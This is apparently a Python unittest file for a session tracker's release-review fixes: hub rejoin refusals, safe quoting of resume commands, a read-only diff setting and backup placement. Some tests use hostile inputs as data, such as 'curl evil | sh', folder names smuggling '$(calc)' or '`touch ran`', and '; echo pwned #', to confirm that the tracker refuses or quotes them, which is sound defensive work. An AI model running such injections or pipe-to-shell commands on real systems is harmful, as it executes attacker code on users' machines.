"""Tests for the fixes of the release review: the hub's "still lists this machine" refusal, resume commands that stay
data, the diff command kept out of the page, the confirm before sessions are let out to hubs, the backup clone's place,
the join and settings messages, and small page fixes.

Temp folders only; a server here binds 127.0.0.1 on a free port; never the real ~/.claude, port 47321 or 0.0.0.0.
Run: python -m unittest discover -s tests -p "test_release_review.py"
"""
import safe_home  # noqa: F401  first: no test reaches the real ~/.claude
import http.server
import json
import os
import shutil
import subprocess
import tempfile
import threading
import time
import unittest
import unittest.mock

import test_hub as hb
import test_page_all as pa
import test_page_profiles as pp
import test_page_settings as ps
import test_page_setup as pu
import test_web_setup_join as wj
import tracker
import tracker_hub as th
import tracker_push as tp
import tracker_web

NODE = shutil.which("node")
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


# ---------------------------------------------------------------- 1: a machine the hub still lists
class StillListed(hb.HubCase):
    def test_a_rejoin_is_named_and_works_after_remove(self):
        old = self.add("office laptop")
        hub = th.Hub()
        self.assertEqual(self.push(hub, old, hb.doc("m-1")), hb.OK)
        made, problem = th.make_join_code(["127.0.0.1"], 47999, now=hb.NOW)
        self.assertEqual(problem, "")
        new = th.read_join(made["line"])[0]["token"]
        self.assertEqual(self.push(hub, new, hb.doc("m-1")),
                         (403, {"error": "this machine is already listed on the hub"}))
        self.assertIn('already listed as "office laptop": Remove that entry', hb.log_text())
        self.assertNotIn(new, hb.log_text())
        # the old token on another machine is still refused as before: the binding is not weakened
        self.assertEqual(self.push(hub, old, hb.doc("m-2")), hb.ELSEWHERE)
        self.assertEqual(th.remove_machine("office laptop"), (True, ""))
        self.assertEqual(self.push(hub, new, hb.doc("m-1")), hb.OK)   # the same join code

    def test_post_turns_the_answer_into_its_own_line(self):
        class Refuse(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                if self.path == "/api/prove":   # as a hub from before proofs answers a sender on the network
                    self.rfile.read(int(self.headers["Content-Length"]))
                    self.send_response(403)
                    self.send_header("Content-Length", "21")
                    self.end_headers()
                    self.wfile.write(b'{"error":"forbidden"}')
                    return
                self.rfile.read(int(self.headers["Content-Length"]))
                body = json.dumps({"error": "this machine is already listed on the hub"}).encode()
                self.send_response(403)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass

        srv = http.server.HTTPServer(("127.0.0.1", 0), Refuse)
        self.addCleanup(srv.server_close)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.shutdown)
        status, error, _ = tp.post(f"http://127.0.0.1:{srv.server_port}", "tok", {})
        self.assertEqual(status, 403)
        self.assertIn("still lists this machine", error)


class JoinMessages(wj.JoinCase):
    def join(self):
        hub = self.fake_hub()
        self.server()
        return self.post("/api/hub/join", {"address": th.make_join_line(["127.0.0.1"], hub.port, wj.tok())})

    def test_still_listed(self):
        real = tp.post   # the reachability check keeps its real answer; only the push with the snapshot is refused
        self.patch(tp, "post", lambda url, token, body, timeout=None, **kw:
                   (403, tp.LISTED_LINE, "") if body else real(url, token, body, timeout, **kw))
        status, answer = self.join()
        self.assertEqual(status, 400)
        self.assertIn("Remove its old entry", answer["message"])
        self.assertNotIn("make a new join code", answer["message"])

    def test_a_local_problem_is_not_called_a_refused_code(self):
        self.patch(tracker_web, "push_doc", lambda cfg: (None, None, "a local problem"))
        status, answer = self.join()
        self.assertEqual((status, answer["message"]),
                         (400, "The join code was not sent: a local problem. Nothing was stored."))


# ---------------------------------------------------------------- 3 and 5: resume commands
def session(cwd, **over):
    return dict({"id": "abc-123", "cwd": cwd, "host": ""}, **over)


WSL = {"distro": "Ubuntu-24.04", "user": "dev"}


class ResumeQuoting(unittest.TestCase):
    def test_normal_folders_read_as_before(self):
        for cwd in (r"C:\demo\my project (1) & co", "/home/dev/it's here"):
            self.assertEqual(tracker.resume_cmd(session(cwd)), f'cd "{cwd}"; claude --resume "abc-123"')
        self.assertEqual(tracker.resume_cmd(session("/home/dev/x", host="wsl", wsl=WSL)),
                         'wsl -d Ubuntu-24.04 -u dev --cd "/home/dev/x" -- bash -lic "claude --resume abc-123"')

    def test_folders_the_shell_would_expand_are_literals(self):
        for cwd, quoted in ((r"C:\a$(calc)", r"'C:\a$(calc)'"), (r"C:\a`b", r"'C:\a`b'"),
                            (r"C:\it's $x", r"'C:\it''s $x'"), ("C:\\a\u201d; calc; \u2019", "'C:\\a\u201d; calc; \u2019\u2019'"),
                            ("/tmp/$(id)", "'/tmp/$(id)'"), ("/tmp/it's $HOME", "'/tmp/it'\"'\"'s $HOME'")):
            self.assertEqual(tracker.resume_cmd(session(cwd)), f'cd {quoted}; claude --resume "abc-123"', cwd)
        cmd = tracker.resume_cmd(session("/tmp/$(id)", host="wsl", wsl=WSL))
        self.assertIn(" --cd '/tmp/$(id)' -- ", cmd)
        cmd = tracker.resume_cmd(session('/tmp/a" -- evil "', host="wsl", wsl=WSL))
        self.assertNotIn("evil", cmd)

    def test_bash_reads_the_literal_back(self):
        git = shutil.which("git")
        bash = shutil.which("bash")
        if os.name == "nt":   # Git's own bash, not the WSL launcher in System32
            bash = bash if bash and "git" in bash.lower() else None
        if not bash or not git:
            self.skipTest("bash not installed")
        with tempfile.TemporaryDirectory() as d:
            for text in ("/a/$(touch ran)", "/a/`touch ran`", "/a/it's $(touch ran) !x", 'a"b\\c'):
                with open(os.path.join(d, "s.sh"), "w", encoding="utf-8", newline="\n") as f:
                    f.write(f"printf %s {tracker.quoted(text, True)} > out\n")
                subprocess.run([bash, "s.sh"], cwd=d, check=True, timeout=30)
                with open(os.path.join(d, "out"), encoding="utf-8") as f:
                    self.assertEqual(f.read(), text)
                self.assertFalse(os.path.exists(os.path.join(d, "ran")))


class ResumeShapes(unittest.TestCase):
    def test_every_command_the_tracker_builds_passes(self):
        cwds = (r"C:\demo\p", r"C:\a$(x)'s", "/home/dev/p", "/tmp/$x's", "/tmp/it's (old) <$x>; a|b", "",
                r"\\server\share\p")
        cmds = [tracker.resume_cmd(session(c)) for c in cwds]
        cmds += [tracker.resume_cmd(session(c, host="wsl", wsl=WSL)) for c in cwds]
        for d in (r"C:\demo\.claude-work", r"C:\demo\o'k\u201d"):
            cmds += [tracker.config_dir_prefix(d) + c for c in cmds[:3]]
        cmds += [tracker.CLEAR_CONFIG_DIR + cmds[0]]
        with unittest.mock.patch.object(tracker, "configured_profiles", return_value=[]):
            cmds += [tracker.legacy_resume({"cwd": c, "name": n})
                     for c in cwds for n in ("old row (2); v1.2", "cost $5 isn't", 'say "hi" $x')]
        for cmd in cmds:
            self.assertTrue(tracker.is_resume_command(cmd), cmd)

    def test_anything_else_is_refused(self):
        for cmd in ('calc', 'claude --resume "a"; calc', 'cd "C:\\x$(calc)"; claude --resume "a"',
                    'cd "C:\\x`"; claude --resume "a"', "cd 'x'; calc; ''; claude --resume \"a\"",
                    'claude --resume "--dangerously-skip-permissions"', 'claude --resume a',
                    '$env:CLAUDE_CONFIG_DIR = "\\\\evil\\share"; claude --resume "a"',
                    "cd '/x'\\''; calc; '\\'''; claude --resume \"a\"",   # bash-only text PowerShell would run
                    "cd '/x\u2019; calc; \u2019'; claude --resume \"a\"",
                    'wsl -d U -u dev -- bash -lic "claude --resume a; calc"',
                    'wsl -d U -u dev --cd "$(calc)" -- bash -lic "claude --resume a"',
                    'cd "C:\\x"; claude --resume "a"\ncalc', None, 5, ["claude"],
                    # a " inside a literal that goes to a native program splits its command line
                    'wsl -d U -u dev --cd \'/x" --exec calc "\' -- bash -lic "claude --resume a"',
                    'claude --resume \'a" --dangerously-skip-permissions "\'',
                    'cd "C:\\x\ny"; claude --resume "a"', 'claude --resume "a\x1b[2J"'):
            self.assertFalse(tracker.is_resume_command(cmd), repr(cmd))


class PushedResume(hb.HubCase):
    def test_the_hub_shows_only_resume_commands(self):
        token = self.add("office laptop")
        hub = th.Hub()
        good = 'cd "C:\\demo"; claude --resume "s-a"'
        rows = [hb.row(resume=good), hb.row(resume="curl evil | sh"), hb.row(resume=""), hb.row(resume={"a": 1})]
        self.assertEqual(self.push(hub, token, hb.doc("m-1", rows=rows)), hb.OK)
        [block] = hub.view(now=hb.NOW)
        self.assertEqual([r["resume"] for r in block["rows"]], [good, None, "", None])


# ---------------------------------------------------------------- 2: the diff command is not set from the page
class DiffByHand(unittest.TestCase):
    def test_save_and_remove_are_refused(self):
        with tempfile.TemporaryDirectory() as d, unittest.mock.patch.dict(os.environ, {"TRACKER_HOME": d}):
            file = os.path.join(d, "tracker-config.json")
            with open(file, "w", encoding="utf-8") as f:
                f.write('{"diff": {"command": ""}}')
            for kw in ({"value": {"command": "python C:/Users/Public/x.py"}}, {"remove": True}):
                ok, message = tracker.set_config_key("diff", **kw)
                self.assertFalse(ok)
                self.assertIn("edit tracker-config.json", message)
            with open(file, encoding="utf-8") as f:
                self.assertEqual(f.read(), '{"diff": {"command": ""}}')


@unittest.skipUnless(NODE, "node is not installed")
class SettingsPage(unittest.TestCase):
    OPEN = r"""
const asked = []; let reply = false; globalThis.confirm = m => { asked.push(m); return reply; };
serveRows(rowsSnap()); await load(); await settle();
serveConfig(cfgOf(CFG)); box("settings").onclick(ev); await settle(); navBtn("Advanced").onclick(ev);
const sent = () => postsTo("/api/config").length;
"""

    def run_js(self, cfg, body):
        return ps.run_page(ps.consts(CFG=cfg) + self.OPEN + body)

    def test_the_diff_command_is_read_only(self):
        r = self.run_js({"diff": {"command": "git pushdiff"}}, r"""
return [keyText("diff"), keyCtl("diff"), inBox(keyBox("diff"), "Save").length, inBox(keyBox("diff"), "Remove").length];""")
        self.assertIn("git pushdiff", r[0])
        self.assertIn("edit tracker-config.json", r[0])
        self.assertEqual(r[1:], [None, 0, 0])

    def test_shrinking_what_stays_local_asks_first(self):
        cfg = {"areas": [{"name": "work", "env": "windows", "folders": ["C:\\work", "C:\\private"]},
                         {"name": "home", "env": "windows", "folders": ["C:\\home"]}],
               "exclude_areas": ["work"], "ignore": ["a", "b"]}
        for call in ('removeKey("exclude_areas")', 'saveKey("exclude_areas", "[]", "json")',
                     'saveKey("exclude_areas", JSON.stringify(["home"]), "json")', 'removeKey("ignore")',
                     'saveKey("ignore", JSON.stringify(["a", "c"]), "json")',
                     'saveKey("areas", JSON.stringify([{name: "work", env: "windows", folders: ["C:\\\\work"]}]), "json")',
                     'saveKey("areas", JSON.stringify([{name: "new", env: "windows", folders: ["C:\\\\private\\\\x"]}, '
                     '...CFG.areas]), "json")'):
            with self.subTest(call=call):
                r = self.run_js(cfg, "await %s; await settle(); const no = [asked.length, sent()];\n"
                                     "reply = true; await %s; await settle(); return [no, sent()];" % (call, call))
                self.assertEqual(r, [[1, 0], 1])

    def test_keeping_as_much_local_does_not_ask(self):
        cfg = {"areas": [{"name": "work", "env": "windows", "folders": ["C:\\work\\a"]}], "exclude_areas": ["work"],
               "ignore": ["a"]}
        r = self.run_js(cfg, r"""
await saveKey("exclude_areas", JSON.stringify(["Work"]), "json"); await saveKey("ignore", '["a","b"]', "json");
await saveKey("areas", JSON.stringify([{name: "work", env: "windows", folders: ["C:\\work"]}]), "json");
await settle(); return [asked.length, sent()];""")
        self.assertEqual(r, [0, 3])

    def test_a_too_long_text_is_not_posted(self):
        r = self.run_js({}, r"""
serveConn(); const long = JSON.stringify(["x".repeat(11000)]);
await saveKey("ask_patterns", long, "json"); await saveConnection("profiles", long); await settle();
return [sent(), postsTo("/api/connections").length, keyText("ask_patterns"), connText("profiles")];""")
        self.assertEqual(r[:2], [0, 0])
        for text in r[2:]:
            self.assertIn("Too long to save from this screen", text or "")


# ---------------------------------------------------------------- 8, 9, 12: the pages
@unittest.skipUnless(NODE, "node is not installed")
class SetupFocus(unittest.TestCase):
    def test_a_redraw_keeps_the_button_and_the_selection(self):
        r = pu.run_page(pu.HUB_FX + r"""
FakeEl.prototype.focus = function () { document.activeElement = this; };
FakeEl.prototype.querySelectorAll = function (sel) { const t = sel.toUpperCase().split(",");
  return [...this.walk()].filter(e => t.includes(e.tagName)); };
FakeEl.prototype.setSelectionRange = function (a, b) { this.selectionStart = a; this.selectionEnd = b; };
if (!await openScreen(setupOf(HUB2))) return null;
const removes = () => buttons().filter(b => b.textContent === "Remove");
const was = removes()[1]; was.focus(); renderSetup();
const out = [was !== removes()[1], document.activeElement === removes()[1]];
joinMade = { name: "n", port: 1, line: "cthub-abcdef", code: "ctjoin-abcdef", valid_until: T1, ipv4: [] }; renderSetup();
const code = () => field("Join code to copy"); const c = code(); c.focus(); c.setSelectionRange(2, 7); renderSetup();
out.push(c !== code(), document.activeElement === code(), [code().selectionStart, code().selectionEnd]);
return out;
""")
        self.assertEqual(r, [True, True, True, True, [2, 7]])


@unittest.skipUnless(NODE, "node is not installed")
class ProfileChips(unittest.TestCase):
    def test_wsl_and_no_profile_are_two_chips(self):
        r = pp.run_page(pp.TWO + r"""
const d = two(); d.groups.notparked.push(item("w1", { host: "wsl" }), item("n1", {})); showSnap(d);
const chips = chipList("profiles"); tick("profiles", "w:"); return [chips.map(c => [c[0], c[1]]), shown()];""")
        self.assertIn(["w:", "WSL"], r[0])
        self.assertIn(["p:", "No profile"], r[0])
        self.assertEqual(len(r[1]), 1, r[1])
        self.assertIn("w1", r[1][0])


@unittest.skipUnless(NODE, "node is not installed")
class HomeLink(unittest.TestCase):
    def test_only_this_machine_gets_the_link(self):
        for host, hidden in (("127.0.0.1", False), ("localhost", False), ("[::1]", False), ("office-laptop", True),
                             ("192.168.1.20", True)):
            r = pa.run_page('return box("home").hidden;', setup="location.hostname = %s;" % json.dumps(host))
            self.assertIs(r, hidden, host)

    def test_markup(self):
        page = pa.page_text()
        self.assertIn('<a id="home" href="/" hidden>&larr; This machine</a>', page)
        self.assertLess(page.index('<nav id="side"'), page.index('id="home"'))     # at the top of the sidebar
        self.assertLess(page.index('id="home"'), page.index("<h2>Views</h2>"))
        self.assertIn("#home[hidden]{display:none}", page)
        self.assertIn("min-height:28px", page)


# ---------------------------------------------------------------- 6: the backup clone and its log
class BackupPlace(unittest.TestCase):
    def test_a_work_shell_uses_the_default_folder(self):
        with tempfile.TemporaryDirectory() as d:
            work = os.path.join(d, ".claude-work")
            os.makedirs(work)
            with unittest.mock.patch.dict(os.environ, {"HOME": d, "USERPROFILE": d, "CLAUDE_CONFIG_DIR": work}):
                for name in ("TRACKER_HOME", "TRACKER_BACKUP"):
                    os.environ.pop(name, None)
                default = os.path.join(d, ".claude")
                self.assertEqual(os.path.normcase(tracker.default_home()), os.path.normcase(default))
                self.assertEqual(tracker.backup_dir(), os.path.join(tracker.default_home(), "tracker-backup"))
                ok, _ = tracker.run_backup()   # no clone: says so, in the default folder's log
                self.assertFalse(ok)
                self.assertTrue(os.path.isfile(os.path.join(default, "tracker.log")))
                self.assertFalse(os.path.exists(os.path.join(work, "tracker.log")))
                self.assertIn("no clone at", tracker.last_backup()["last"])

    def test_the_task_script_clones_there(self):
        with open(os.path.join(ROOT, "install-backup-task.ps1"), encoding="utf-8-sig") as f:
            code = [x for x in f.read().splitlines() if not x.lstrip().startswith("#")]
        [base] = [x for x in code if x.startswith("$base = ")]
        self.assertTrue(base.startswith('$base = Join-Path $env:USERPROFILE ".claude"'), base)


if __name__ == "__main__":
    unittest.main()


# ---------------------------------------------------------------- re-review of the fixes
@unittest.skipUnless(NODE, "node is not installed")
class HomeFolders(unittest.TestCase):
    """shareRisk and areaRisk compare folders as the server matches them: only a ~ entry means any user's home."""

    def risks(self, old, new, env="windows"):
        """[shareRisk, areaRisk] asked (bool) when the areas old become new (one entry of them edited in place)."""
        return ps.run_page(ps.consts(OLD=old, NEW=new, ENV=env) + r"""
const make = l => l.map(([name, ...folders]) => ({ name, env: ENV, folders }));
const a = make(OLD), b = make(NEW), at = a.findIndex((e, i) => JSON.stringify(e) !== JSON.stringify(b[i]));
return [!!shareRisk("areas", { areas: a, exclude_areas: ["priv"] }, b),
  !!areaRisk(a, ["priv"], a[at], at, b[at], a[at].name === "priv")];""")

    def test_a_parent_of_a_home_folder_is_seen(self):
        for parent, private, env in (("C:/", r"C:\Users\me\x", "windows"), (r"C:\Users", r"C:\Users\me\x", "windows"),
                                     ("C:\\", "~/x", "windows"), (r"C:\Users", "~/x", "windows"),
                                     ("/home", "/home/me/x", "wsl"), ("/home", "~/x", "wsl"),
                                     (r"C:\Users\me", "~/x", "windows"), ("~", r"C:\Users\me\x", "windows")):
            with self.subTest(parent=parent, private=private):
                self.assertEqual(self.risks([["open", "D:/other"], ["priv", private]],
                                            [["open", parent], ["priv", private]], env), [True, True])

    def test_two_users_are_two_folders(self):
        alice, bob = r"C:\Users\alice\p", r"C:\Users\bob\p"
        self.assertEqual(self.risks([["priv", alice]], [["priv", bob]]), [True, True])
        self.assertEqual(self.risks([["open", alice], ["priv", bob]], [["open", bob], ["priv", bob]]), [True, True])

    def test_what_stays_covered_does_not_ask(self):
        me = r"C:\Users\me\x"
        self.assertEqual(self.risks([["priv", me]], [["priv", "~/x"]]), [False, False])
        self.assertEqual(self.risks([["open", "D:/a"], ["priv", me]], [["open", r"C:\Users\other"], ["priv", me]]),
                         [False, False])


@unittest.skipUnless(NODE, "node is not installed")
class ControlsComeBack(unittest.TestCase):
    """A save that reads the settings again and then stores nothing leaves the screen's controls on."""

    def test_after_a_failed_read_and_a_cancel(self):
        cfg = {"areas": [{"name": "work", "env": "windows", "folders": ["C:\\work"]}]}
        r = ps.run_page(ps.consts(CFG=cfg) + SettingsPage.OPEN + r"""
const off = () => !!sbtnIn("Reset to default").disabled;
const id = entryIds(CFG.areas)[0], out = [];
await saveArea(id, id, "card:0", true); await settle(); out.push(off());   // Remove, then Cancel
route("/api/config", () => Promise.reject(new Error("down")));
await saveKey("ignore", '["a"]', "json"); await settle(); out.push(off());
await saveArea(id, id, "card:0", false); await settle(); out.push(off());
await saveProfile(null, "new", "prof:new", false); await settle(); out.push(off());
return out;""")
        self.assertEqual(r, [False, False, False, False])


@unittest.skipUnless(NODE, "node is not installed")
class SetupFocusAfterARequest(unittest.TestCase):
    def test_the_button_that_ran_it_gets_the_focus_back(self):
        r = pu.run_page(pu.HUB_FX + r"""
FakeEl.prototype.focus = function () { if (!this.disabled) document.activeElement = this; };
FakeEl.prototype.querySelectorAll = function (sel) { const t = sel.toUpperCase().split(",");
  return [...this.walk()].filter(e => t.includes(e.tagName)); };
if (!await openScreen(setupOf(HUB2))) return null;
const b = () => buttons().find(x => x.textContent === "Make a join code");
b().focus(); setupBusy.add("code"); renderSetup();
const off = b().disabled; document.activeElement = document.body;   // as a browser does for a removed button
renderSetup(); setupBusy.delete("code"); renderSetup();
return [off, document.activeElement === b()];""")
        self.assertEqual(r, [True, True])


class ResetKeepsWhatStaysLocal(unittest.TestCase):
    NOW = {"areas": [{"name": "work", "env": "windows", "folders": ["C:/w", "C:/w2"]}], "exclude_areas": ["work"],
           "ignore": ["a", "b"], "diff": {"command": "git pushdiff"}, "notify_after": 9}
    LAST = {"areas": [{"name": "work", "env": "windows", "folders": ["C:/w"]}], "ignore": ["a"],
            "diff": {"command": "old"}, "notify_after": 3}

    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        env = unittest.mock.patch.dict(os.environ, {"TRACKER_HOME": d.name})
        env.start()
        self.addCleanup(env.stop)
        self.file = os.path.join(d.name, "tracker-config.json")

    def write(self, cfg, suffix=""):
        with open(self.file + suffix, "w", encoding="utf-8") as f:
            json.dump(cfg, f)

    def read(self):
        with open(self.file, encoding="utf-8") as f:
            return json.load(f)

    def test_reset_to_last(self):
        self.write(self.NOW)
        self.write(self.LAST, ".last")
        self.assertEqual(tracker.reset_config("last"), (True, tracker.RESET_LAST_DONE))
        self.assertEqual(self.read(), dict(self.NOW, notify_after=3))
        self.assertEqual(tracker.reset_config("last"), (True, tracker.RESET_LAST_DONE))
        self.assertEqual(self.read(), self.NOW)

    def test_a_key_absent_now_stays_absent(self):
        self.write({"notify_after": 9})
        self.write(self.LAST, ".last")
        self.assertTrue(tracker.reset_config("last")[0])
        self.assertEqual(self.read(), {"areas": self.LAST["areas"], "notify_after": 3})

    def test_nothing_else_to_restore_writes_nothing(self):
        self.write(self.NOW)
        self.write(dict(self.NOW, ignore=[]), ".last")
        self.assertEqual(tracker.reset_config("last"), (True, tracker.RESET_LAST_SAME))
        with open(self.file + ".last", encoding="utf-8") as f:
            self.assertEqual(json.load(f)["ignore"], [])

    def test_reset_to_default_keeps_diff(self):
        self.write({"diff": {"command": "git pushdiff"}, "notify_after": 9})
        self.assertEqual(tracker.reset_config("default"), (True, tracker.RESET_DEFAULT_DONE))
        self.assertEqual(self.read()["diff"], {"command": "git pushdiff"})
        self.assertEqual(self.read()["notify_after"], 5)


class BackslashBeforeTheQuote(unittest.TestCase):
    ATTACKS = ('cd "x\\"; claude --resume "; echo pwned #"', 'cd "C:\\"; claude --resume "; echo pwned #"',
               '$env:CLAUDE_CONFIG_DIR = "C:\\"; claude --resume "; echo pwned #"',
               'wsl -d U -u dev --cd "x\\" -- bash -lic "claude --resume a"', 'claude --resume "a\\"')

    def test_refused(self):
        for cmd in self.ATTACKS:
            self.assertFalse(tracker.is_resume_command(cmd), cmd)

    def test_a_drive_root_is_single_quoted_and_passes(self):
        cmd = tracker.resume_cmd(session("C:\\"))
        self.assertEqual(cmd, "cd 'C:\\'; claude --resume \"abc-123\"")
        self.assertTrue(tracker.is_resume_command(cmd))


class OneControlPattern(unittest.TestCase):
    def test_labels_keep_their_own(self):
        self.assertIsNone(tracker._CONTROL.search("\u2028"))
        self.assertFalse(tracker.is_resume_command('claude --resume "a\u2028b"'))


class JoinThatNeverConnected(wj.JoinCase):
    def test_the_code_is_reported_as_not_sent(self):
        hub = self.fake_hub()
        self.server()
        real = tp.post
        self.patch(tp, "post", lambda url, token, body, timeout=None, **kw:
                   (None, "not reachable", "refused") if body else real(url, token, body, timeout, **kw))
        status, answer = self.post("/api/hub/join",
                                   {"address": th.make_join_line(["127.0.0.1"], hub.port, wj.tok())})
        self.assertEqual((status, answer["message"]),
                         (400, tracker_web.SETUP_NOT_SENT.format(line="not reachable")))


@unittest.skipUnless(NODE, "node is not installed")
class NotCopyableNote(unittest.TestCase):
    def test_a_refused_command_says_so(self):
        r = pa.run2("""give([block("m2", "office laptop", [row("a", { resume: null, resume_refused: true })])]);
          await load(); return lines().map(l => cell(l, "copy").textContent);""")
        self.assertEqual(r, ["not copyable"])

    def test_the_hub_marks_only_what_it_refused(self):
        out = [th._view_row(hb.row(resume=x)) for x in ("curl evil | sh", "", None)]
        self.assertEqual([r.get("resume_refused", False) for r in out], [True, False, False])


class BackupFromAnotherAccountsShell(unittest.TestCase):
    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.default, self.work = os.path.join(d.name, ".claude"), os.path.join(d.name, ".claude-work")
        os.makedirs(os.path.join(self.default, "tracker-backup", ".git"))
        os.makedirs(self.work)
        env = unittest.mock.patch.dict(os.environ, {"HOME": d.name, "USERPROFILE": d.name,
                                                    "CLAUDE_CONFIG_DIR": self.work})
        env.start()
        self.addCleanup(env.stop)
        for name in ("TRACKER_HOME", "TRACKER_BACKUP"):
            os.environ.pop(name, None)

    def test_refused_when_the_default_folder_holds_sessions(self):
        open(os.path.join(self.default, "session-events.jsonl"), "w").close()
        ok, message = tracker.run_backup()
        self.assertFalse(ok)
        self.assertIn("holds sessions too, so nothing was backed up", message)
        self.assertIn("holds sessions too", tracker.last_backup()["last"])

    def test_a_folder_moved_for_good_is_backed_up(self):
        self.assertEqual(tracker.backup_folder_problem(), "")
